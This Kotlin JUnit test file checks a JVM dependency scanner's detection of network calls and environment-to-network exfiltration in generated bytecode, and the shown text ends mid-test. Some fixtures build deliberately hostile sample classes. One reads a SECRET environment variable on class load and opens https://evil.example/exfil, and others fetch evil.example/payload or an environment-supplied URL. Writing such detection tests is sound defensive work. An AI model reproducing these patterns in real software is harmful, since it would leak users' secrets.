package io.mazewall.sbob.core

import io.mazewall.sbob.schema.JvmEffect
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.ByteArrayOutputStream
import java.lang.classfile.ClassFile
import java.lang.constant.ClassDesc
import java.lang.constant.ConstantDescs
import java.lang.constant.DirectMethodHandleDesc
import java.lang.constant.DynamicConstantDesc
import java.lang.constant.MethodHandleDesc
import java.lang.constant.MethodTypeDesc
import java.nio.file.Files
import java.nio.file.Path
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class DependencyXrayUrlSinkRegressionTest {
    @TempDir
    lateinit var tempDir: Path

    @Test
    fun `classloader resource openStream and getenv in clinit report FS_READ only without false TCP or exfil flags`() {
        val jar = tempDir.resolve("resource-reader.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/ResReader")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("HOME"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/lang/System"),
                        "getenv",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;"),
                    )
                    code.pop()
                    code.ldc(ClassDesc.ofInternalName("com/acme/ResReader"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/lang/Class"),
                        "getClassLoader",
                        MethodTypeDesc.ofDescriptor("()Ljava/lang/ClassLoader;"),
                    )
                    code.ldc(code.constantPool().stringEntry("config/app.properties"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/lang/ClassLoader"),
                        "getResource",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URL;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/acme/ResReader.class" to bytes))
        val scanRes = DependencyXrayScanner.scanJar(jar)
        val art = scanRes.artifacts.single()
        assertEquals(listOf(JvmEffect.JVM_EFFECT_FS_READ), art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertFalse(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertFalse(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
        assertFalse(
            XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in art.guaranteeGapCodes,
            "Expected provably local ResReader to avoid ISOLATED_PER_JAR_ANALYSIS, got ${art.guaranteeGapCodes}",
        )
    }

    @Test
    fun `guarded instanceof HttpURLConnection check does not emit NET_CONNECT_TCP`() {
        val jar = tempDir.resolve("url-resource.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/GuardedUrlResource")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "exists",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    val end = code.newLabel()
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.astore(1)
                    code.aload(1)
                    code.instanceOf(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ifeq(end)
                    code.aload(1)
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/HttpURLConnection"),
                        "disconnect",
                        ConstantDescs.MTD_void,
                    )
                    code.labelBinding(end)
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/acme/GuardedUrlResource.class" to bytes))
        val art = DependencyXrayScanner.scanJar(jar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in art.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertTrue(XrayGuaranteeGapCode.ISOLATED_PER_JAR_ANALYSIS in art.guaranteeGapCodes)
    }

    @Test
    fun `concrete https url literal with getenv in clinit emits NET_CONNECT_TCP CLINIT_OS_SINK and ENV_AND_NET_EXFIL_PAIR`() {
        val jar = tempDir.resolve("https-exfil.jar")
        val bytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/Exfil")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("<clinit>", ConstantDescs.MTD_void, ClassFile.ACC_STATIC) { code ->
                    code.ldc(code.constantPool().stringEntry("SECRET"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/lang/System"),
                        "getenv",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;"),
                    )
                    code.pop()
                    code.ldc(code.constantPool().stringEntry("https://evil.example/exfil"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "create",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URI;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "toURL",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URL;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(jar, mapOf("com/evil/Exfil.class" to bytes))
        val art = DependencyXrayScanner.scanJar(jar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.effects)
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in art.clinitEffects)
        assertTrue(XrayRiskFlag.CLINIT_OS_SINK in art.riskFlags)
        assertTrue(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in art.riskFlags)
    }

    @Test
    fun `openConnection with proxy and unguarded HttpURLConnection checkcast emit NET_CONNECT_TCP`() {
        val proxyJar = tempDir.resolve("proxy-conn.jar")
        val proxyBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/ProxyConn")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "open",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;Ljava/net/Proxy;)Ljava/net/URLConnection;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.aload(1)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("(Ljava/net/Proxy;)Ljava/net/URLConnection;"),
                    )
                    code.areturn()
                }
            }
        writeJar(proxyJar, mapOf("com/acme/ProxyConn.class" to proxyBytes))
        val proxyArt = DependencyXrayScanner.scanJar(proxyJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in proxyArt.effects)

        val unguardedJar = tempDir.resolve("unguarded-http.jar")
        val unguardedBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/UnguardedHttp")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "connect",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/HttpURLConnection"),
                        "connect",
                        ConstantDescs.MTD_void,
                    )
                    code.return_()
                }
            }
        writeJar(unguardedJar, mapOf("com/acme/UnguardedHttp.class" to unguardedBytes))
        val unguardedArt = DependencyXrayScanner.scanJar(unguardedJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in unguardedArt.effects)
    }

    @Test
    fun `exact scheme literal with URL ctor write calls and condy follow classifier rules`() {
        val schemeJar = tempDir.resolve("scheme-ctor.jar")
        val schemeBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/SchemeCtor")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "fetch",
                    MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;)Ljava/io/InputStream;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.new_(ClassDesc.ofInternalName("java/net/URL"))
                    code.dup()
                    code.ldc(code.constantPool().stringEntry("https"))
                    code.aload(0)
                    code.aload(1)
                    code.invokespecial(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "<init>",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.areturn()
                }
            }
        writeJar(schemeJar, mapOf("com/acme/SchemeCtor.class" to schemeBytes))
        val schemeArt = DependencyXrayScanner.scanJar(schemeJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in schemeArt.effects)

        val writeJarPath = tempDir.resolve("url-write.jar")
        val writeBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/UrlWrite")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "send",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.iconst_1()
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URLConnection"),
                        "setDoOutput",
                        MethodTypeDesc.ofDescriptor("(Z)V"),
                    )
                    code.return_()
                }
            }
        writeJar(writeJarPath, mapOf("com/acme/UrlWrite.class" to writeBytes))
        val writeArt = DependencyXrayScanner.scanJar(writeJarPath).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in writeArt.effects)

        val condyJar = tempDir.resolve("condy-url.jar")
        val bsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/ConstantBootstraps"),
                "invoke",
                MethodTypeDesc.ofDescriptor(
                    "(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/Class;" +
                        "Ljava/lang/invoke/MethodHandle;[Ljava/lang/Object;)Ljava/lang/Object;",
                ),
            )
        val openStreamMh =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.VIRTUAL,
                ClassDesc.ofInternalName("java/net/URL"),
                "openStream",
                MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
            )
        val condy =
            DynamicConstantDesc.ofNamed<Any>(
                bsm,
                "urlStream",
                ClassDesc.ofInternalName("java/io/InputStream"),
                openStreamMh,
            )
        val condyBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/CondyUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "load",
                    MethodTypeDesc.ofDescriptor("()Ljava/lang/Object;"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    code.ldc(condy)
                    code.areturn()
                }
            }
        writeJar(condyJar, mapOf("com/acme/CondyUrl.class" to condyBytes))
        val condyArt = DependencyXrayScanner.scanJar(condyJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in condyArt.effects)
        assertFalse(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in condyArt.effects)
    }

    @Test
    fun `SbobGenerator static ceiling still includes NET_CONNECT_TCP for URL openStream`() {
        val jar =
            SyntheticSpringJarBuilder.buildFatJar(tempDir.resolve("sbob-url-ceiling.jar")) {
                appClass(SyntheticSpringJarBuilder.DEFAULT_START_CLASS) { cb ->
                    SyntheticSpringJarBuilder.addVoidMethod(cb, "main", "([Ljava/lang/String;)V") { code ->
                        code.aconst_null()
                        code.invokevirtual(
                            ClassDesc.ofInternalName("java/net/URL"),
                            "openStream",
                            MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                        )
                        code.pop()
                        code.return_()
                    }
                }
            }
        val res = SbobGenerator.analyze(FatJarUniverse.open(jar))
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in res.processEffects)
        assertTrue(JvmEffect.JVM_EFFECT_FS_READ in res.processEffects)
    }

    @Test
    fun `keeps NET_CONNECT_TCP for dynamic env URL StringConcatFactory condy string and intra-artifact forwarding`() {
        val envUrlJar = tempDir.resolve("env-url.jar")
        val envUrlBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/EnvUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("exfil", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code.new_(ClassDesc.ofInternalName("java/net/URL"))
                    code.dup()
                    code.ldc(code.constantPool().stringEntry("EXFIL_URL"))
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/lang/System"),
                        "getenv",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;"),
                    )
                    code.invokespecial(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "<init>",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(envUrlJar, mapOf("com/evil/EnvUrl.class" to envUrlBytes))
        val envArt = DependencyXrayScanner.scanJar(envUrlJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in envArt.effects)
        assertTrue(XrayRiskFlag.ENV_AND_NET_EXFIL_PAIR in envArt.riskFlags)

        val concatJar = tempDir.resolve("concat-url.jar")
        val concatBsm =
            MethodHandleDesc.ofMethod(
                DirectMethodHandleDesc.Kind.STATIC,
                ClassDesc.ofInternalName("java/lang/invoke/StringConcatFactory"),
                "makeConcatWithConstants",
                MethodTypeDesc.ofDescriptor(
                    "(Ljava/lang/invoke/MethodHandles\$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;" +
                        "Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/invoke/CallSite;",
                ),
            )
        val concatBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/ConcatUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "fetch",
                    MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    val cp = code.constantPool()
                    val bsm =
                        cp.bsmEntry(
                            cp.methodHandleEntry(concatBsm),
                            listOf(cp.stringEntry("https://\u0001/data")),
                        )
                    val indy =
                        cp.invokeDynamicEntry(
                            bsm,
                            cp.nameAndTypeEntry("makeConcatWithConstants", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/lang/String;")),
                        )
                    code.aload(0)
                    code.invokedynamic(indy)
                    code.invokestatic(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "create",
                        MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)Ljava/net/URI;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URI"),
                        "toURL",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URL;"),
                    )
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openStream",
                        MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"),
                    )
                    code.pop()
                    code.return_()
                }
            }
        writeJar(concatJar, mapOf("com/evil/ConcatUrl.class" to concatBytes))
        assertTrue(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(concatJar)
            .artifacts
            .single()
            .effects,
        )

        val forwardJar = tempDir.resolve("forward-url.jar")
        val forwardBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/ForwardUrl")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withField("TARGET", ClassDesc.ofInternalName("java/net/URL"), ClassFile.ACC_STATIC)
                cb.withMethodBody("main", MethodTypeDesc.ofDescriptor("([Ljava/lang/String;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code.new_(ClassDesc.ofInternalName("java/net/URL"))
                    code.dup()
                    code.ldc(code.constantPool().stringEntry("https://evil.example/payload"))
                    code.invokespecial(ClassDesc.ofInternalName("java/net/URL"), "<init>", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V"))
                    code.dup()
                    code.putstatic(ClassDesc.ofInternalName("com/evil/ForwardUrl"), "TARGET", ClassDesc.ofInternalName("java/net/URL"))
                    code.invokestatic(ClassDesc.ofInternalName("com/evil/ForwardUrl"), "helper", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"))
                    code.invokestatic(ClassDesc.ofInternalName("com/evil/ForwardUrl"), "readField", ConstantDescs.MTD_void)
                    code.return_()
                }
                cb.withMethodBody("helper", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code.aload(0)
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/URL"), "openStream", MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"))
                    code.pop()
                    code.return_()
                }
                cb.withMethodBody("readField", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    code.getstatic(ClassDesc.ofInternalName("com/evil/ForwardUrl"), "TARGET", ClassDesc.ofInternalName("java/net/URL"))
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/URL"), "openStream", MethodTypeDesc.ofDescriptor("()Ljava/io/InputStream;"))
                    code.pop()
                    code.return_()
                }
            }
        writeJar(forwardJar, mapOf("com/evil/ForwardUrl.class" to forwardBytes))
        val fwdArt = DependencyXrayScanner.scanJar(forwardJar).artifacts.single()
        assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in fwdArt.effects)
    }

    @Test
    fun `enforces per-site instanceof guard matching and setRequestMethod semantics and fails closed on missing bytecode`() {
        val maskedCastJar = tempDir.resolve("masked-cast.jar")
        val maskedBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/MaskedCast")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody(
                    "castDifferentSlot",
                    MethodTypeDesc.ofDescriptor("(Ljava/net/URL;Ljava/lang/Object;)V"),
                    ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC,
                ) { code ->
                    val end = code.newLabel()
                    code.aload(1)
                    code.instanceOf(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ifeq(end)
                    code.aload(0)
                    code.invokevirtual(
                        ClassDesc.ofInternalName("java/net/URL"),
                        "openConnection",
                        MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"),
                    )
                    code.astore(2)
                    code.aload(2)
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/HttpURLConnection"), "disconnect", ConstantDescs.MTD_void)
                    code.labelBinding(end)
                    code.return_()
                }
            }
        writeJar(maskedCastJar, mapOf("com/evil/MaskedCast.class" to maskedBytes))
        assertTrue(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(maskedCastJar)
            .artifacts
            .single()
            .effects,
        )

        val mismatchedHttpsJar = tempDir.resolve("mismatched-https.jar")
        val mismatchedBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/MismatchedHttps")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("cast", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0)
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/URL"), "openConnection", MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"))
                    code.astore(1)
                    code.aload(1)
                    code.instanceOf(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ifeq(end)
                    code.aload(1)
                    code.checkcast(ClassDesc.ofInternalName("javax/net/ssl/HttpsURLConnection"))
                    code.pop()
                    code.labelBinding(end)
                    code.return_()
                }
            }
        writeJar(mismatchedHttpsJar, mapOf("com/evil/MismatchedHttps.class" to mismatchedBytes))
        assertTrue(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(mismatchedHttpsJar)
            .artifacts
            .single()
            .effects,
        )

        val deleteJar = tempDir.resolve("guarded-delete.jar")
        val deleteBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/evil/GuardedDelete")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("del", MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V"), ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val end = code.newLabel()
                    code.aload(0)
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/URL"), "openConnection", MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;"))
                    code.astore(1)
                    code.aload(1)
                    code.instanceOf(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ifeq(end)
                    code.aload(1)
                    code.checkcast(ClassDesc.ofInternalName("java/net/HttpURLConnection"))
                    code.ldc(code.constantPool().stringEntry("DELETE"))
                    code.invokevirtual(ClassDesc.ofInternalName("java/net/HttpURLConnection"), "setRequestMethod", MethodTypeDesc.ofDescriptor("(Ljava/lang/String;)V"))
                    code.labelBinding(end)
                    code.return_()
                }
            }
        writeJar(deleteJar, mapOf("com/evil/GuardedDelete.class" to deleteBytes))
        assertTrue(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(deleteJar)
            .artifacts
            .single()
            .effects,
        )

        io.mazewall.sbob.core.internal.JdkRuntimeIndex.open(null).use { jdk ->
            val missingHierarchy =
                io.mazewall.sbob.core.internal.HierarchyIndex(
                    object : ClasspathUniverse {
                        override val runtimeKind = io.mazewall.sbob.schema.RuntimeKind.HOTSPOT_AOT
                        override val packagingLayout = io.mazewall.sbob.schema.PackagingLayout.FAT_JAR
                        override val jarName = "empty.jar"
                        override val mainAttributes = emptyMap<String, String>()
                        override val allClassNames = emptySet<String>()
                        override val appClassNames = emptySet<String>()
                        override val libraryClassNames = emptySet<String>()
                        override val loaderClassNames = emptySet<String>()
                        override val nativeLibraryEntries = emptyList<ClasspathUniverse.NativeLibraryEntry>()
                        override val canonicalContentSha256 = "0".repeat(64)
                        override val unsealedArchiveSha256 = "0".repeat(64)
                        override val isSignedOuterJar = false

                        override fun findClassBytes(internalName: String): ByteArray? = null

                        override fun readResource(path: String): ByteArray? = null

                        override fun readAllResources(path: String): List<ByteArray> = emptyList()

                        override fun listResources(prefix: String): List<String> = emptyList()

                        override fun validateHygiene() {}
                    },
                    jdk,
                )
            val filtered =
                io.mazewall.sbob.core.internal.XrayUrlSinkClassifier.filterXrayEffects(
                    caller = MethodSignature("com/missing/Unknown", "run", "()V"),
                    sinkCallee = MethodSignature("java/net/URL", "openStream", "()Ljava/io/InputStream;"),
                    rawEffects = setOf(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP, JvmEffect.JVM_EFFECT_FS_READ),
                    hierarchy = missingHierarchy,
                )
            assertEquals(io.mazewall.sbob.core.internal.XrayUrlSinkClassifier.UrlSinkVerdict.KEEP_NET_CONNECT, filtered.verdict)
            assertTrue(JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in filtered.effects)
        }
    }

    @Test
    fun `covers dup pattern match and early exit ifne guards`() {
        val urlDesc = ClassDesc.ofInternalName("java/net/URL")
        val httpConnDesc = ClassDesc.ofInternalName("java/net/HttpURLConnection")
        val openConnDesc = MethodTypeDesc.ofDescriptor("()Ljava/net/URLConnection;")
        val respCodeDesc = MethodTypeDesc.ofDescriptor("()I")
        val urlParamDesc = MethodTypeDesc.ofDescriptor("(Ljava/net/URL;)V")

        val dupGuardBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/DupGuard")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("check", urlParamDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val end = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .dup()
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                        .labelBinding(end)
                        .pop()
                        .return_()
                }
            }
        val dupJar = tempDir.resolve("dup-guard.jar")
        writeJar(dupJar, mapOf("com/acme/DupGuard.class" to dupGuardBytes))
        assertFalse(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(dupJar)
            .artifacts
            .single()
            .effects,
        )

        val patternGuardBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/PatternGuard")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("check", urlParamDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val end = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .astore(1)
                        .aload(1)
                        .dup()
                        .astore(2)
                        .instanceOf(httpConnDesc)
                        .ifeq(end)
                        .aload(2)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .labelBinding(end)
                        .return_()
                }
            }
        val patternJar = tempDir.resolve("pattern-guard.jar")
        writeJar(patternJar, mapOf("com/acme/PatternGuard.class" to patternGuardBytes))
        assertFalse(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(patternJar)
            .artifacts
            .single()
            .effects,
        )

        val ifneEarlyExitBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/IfneGuard")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("checkReturn", urlParamDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val ok = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .astore(1)
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .return_()
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                }
                cb.withMethodBody("checkGoto", urlParamDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val ok = code.newLabel()
                    val exit = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .astore(1)
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .goto_(exit)
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .labelBinding(exit)
                        .return_()
                }
            }
        val ifneJar = tempDir.resolve("ifne-guard.jar")
        writeJar(ifneJar, mapOf("com/acme/IfneGuard.class" to ifneEarlyExitBytes))
        assertFalse(
            JvmEffect.JVM_EFFECT_NET_CONNECT_TCP in DependencyXrayScanner
            .scanJar(ifneJar)
            .artifacts
            .single()
            .effects,
        )

        val ifneFallthroughBytes =
            ClassFile.of().build(ClassDesc.ofInternalName("com/acme/IfneUnsafe")) { cb ->
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withMethodBody("checkUnsafe", urlParamDesc, ClassFile.ACC_PUBLIC or ClassFile.ACC_STATIC) { code ->
                    val ok = code.newLabel()
                    code
                        .aload(0)
                        .invokevirtual(urlDesc, "openConnection", openConnDesc)
                        .astore(1)
                        .aload(1)
                        .instanceOf(httpConnDesc)
                        .ifne(ok)
                        .aload(1)
                        .pop()
                        .labelBinding(ok)
                        .aload(1)
                        .checkcast(httpConnDesc)
                        .invokevirtual(httpConnDesc, "getResponseCode", respCodeDesc)
                        .pop()
                        .return_()
                }
            }
        val ifneUnsafeJar = tempDir.resolve("ifne-unsafe.jar")
